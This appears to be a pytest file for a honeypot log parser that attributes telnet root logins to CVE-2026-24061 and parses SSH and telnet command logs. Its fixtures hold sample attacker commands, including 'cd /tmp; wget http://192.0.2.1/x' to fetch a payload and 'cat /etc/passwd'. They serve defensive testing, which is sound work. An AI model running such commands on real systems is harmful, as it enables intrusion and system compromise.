import log_parser as lp

CVE = "CVE-2026-24061"


def write(tmp_path, rel, text):
    path = tmp_path / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)


def parse(tmp_path, modules):
    return lp.parse_all_modules(str(tmp_path), {m: "x" for m in modules}, {})


CVE_AUTH = """\
2026-12-21T15:44:29.827978+00:00 vmi1 login[32]: pam_unix(login:auth): authentication failure; logname=.telnet uid=0 euid=0 tty=/dev/pts/0 ruser= rhost=203.0.113.5  user=root
2026-12-21T15:44:32.523730+00:00 vmi1 login[32]: FAILED LOGIN (1) on '/dev/pts/0' from '203.0.113.5' FOR 'root', Authentication failure
2026-12-21T15:44:40.587867+00:00 vmi1 login[36]: pam_unix(login:session): session opened for user root(uid=0) by .telnet(uid=0)
2026-12-21T15:44:40.589886+00:00 vmi1 login[46]: ROOT LOGIN  on '/dev/pts/0' from '198.51.100.9'
"""
CVE_COMMANDS = """\
2026-12-21T15:44:44.659276+00:00 | 198.51.100.9 | root | id
2026-12-21T15:44:46.285951+00:00 | 198.51.100.9 | root | cd /tmp; wget http://192.0.2.1/x
2026-12-21T15:44:47.000000+00:00 | 203.0.113.5 | root | forged: never logged in
"""


def test_cve_brute_force_is_not_exploitation(tmp_path):
    write(tmp_path, "telnetd/auth.log", CVE_AUTH)
    write(tmp_path, "telnetd/commands.log", CVE_COMMANDS)
    logs = parse(tmp_path, ["cve-2026-24061"])
    failed = [l for l in logs if l["action"] == "Login failed"]
    assert failed and all("cve" not in l for l in failed)
    root = [l for l in logs if l["action"] == "Root login successful"]
    assert len(root) == 1 and root[0]["cve"] == CVE and root[0]["ip"] == "198.51.100.9"
    commands = [l for l in logs if l.get("kind") == "command"]
    assert [c["action"] for c in commands] == ["id", "cd /tmp; wget http://192.0.2.1/x"]
    assert all(c["cve"] == CVE and c["user"] == "root" for c in commands)
    assert all(c["ip"] == "198.51.100.9" for c in commands)


TELNET_AUTH = """\
2026-12-21T15:41:39.332290+00:00 h login[52]: FAILED LOGIN (1) on '/dev/pts/0' from '192.0.2.7' FOR 'admin', Authentication failure
2026-12-21T15:41:44.298704+00:00 h login[54]: pam_unix(login:session): session opened for user www(uid=1000) by .telnet(uid=0)
2026-12-21T15:41:44.299000+00:00 h login[54]: pam_warn(login:session): function=[pam_sm_open_session] flags=0 service=[login] terminal=[/dev/pts/0] user=[www] ruser=[<unknown>] rhost=[192.0.2.7]
2026-12-21T15:42:00.000000+00:00 h login[60]: pam_warn(login:session): function=[pam_sm_open_session] flags=0 service=[login] terminal=[/dev/pts/1] user=[root] ruser=[<unknown>] rhost=[192.0.2.8]
"""


def test_telnet_session_from_pam_warn(tmp_path):
    write(tmp_path, "telnet/auth.log", TELNET_AUTH)
    write(tmp_path, "telnet/commands.log",
          "2026-12-21T15:41:47.624181+00:00 | 192.0.2.7 | www | uname -a\n")
    logs = parse(tmp_path, ["telnet"])
    ok = [l for l in logs if l["action"] == "Login successful"]
    assert len(ok) == 1 and ok[0]["user"] == "www" and ok[0]["ip"] == "192.0.2.7"
    assert all("cve" not in l for l in logs)
    assert [l["action"] for l in logs if l.get("kind") == "command"] == ["uname -a"]


def test_legacy_command_formats_still_parse(tmp_path):
    write(tmp_path, "ssh/sshd.log",
          "2026-12-21T10:00:00.000001+00:00 h sshd[9]: Accepted password for user from 192.0.2.10 port 5 ssh2\n")
    write(tmp_path, "ssh/commands.log",
          "2026-12-21 10:00:05 | 192.0.2.10 | cat /etc/passwd | grep root\n"
          "2026-12-21T10:00:06.000000+00:00 | 192.0.2.10 | deploy | ls | wc -l\n")
    write(tmp_path, "telnet/auth.log",
          "2026-12-21T10:00:00.000001+00:00 h login[3]: 'admin' logged in on '/dev/pts/0' from '192.0.2.11'\n")
    write(tmp_path, "telnet/commands.log", "2026-12-21 10:00:07 | 192.0.2.11 | admin | 12 id\n")
    logs = parse(tmp_path, ["ssh", "telnet"])
    cmds = {(l["protocol"], l["action"], l.get("user")) for l in logs if l.get("kind") == "command"}
    assert ("ssh", "cat /etc/passwd | grep root", None) in cmds
    assert ("ssh", "ls | wc -l", "deploy") in cmds
    assert ("telnet", "id", "admin") in cmds


def test_audit_line_with_unknown_source_is_skipped(tmp_path):
    write(tmp_path, "ssh/sshd.log",
          "2026-12-21T10:00:00.000001+00:00 h sshd[9]: Accepted password for user from 192.0.2.10 port 5 ssh2\n")
    write(tmp_path, "ssh/commands.log", "2026-12-21T10:00:06.000000+00:00 | unknown | deploy | id\n")
    logs = parse(tmp_path, ["ssh"])
    assert not [l for l in logs if l.get("kind") == "command"]
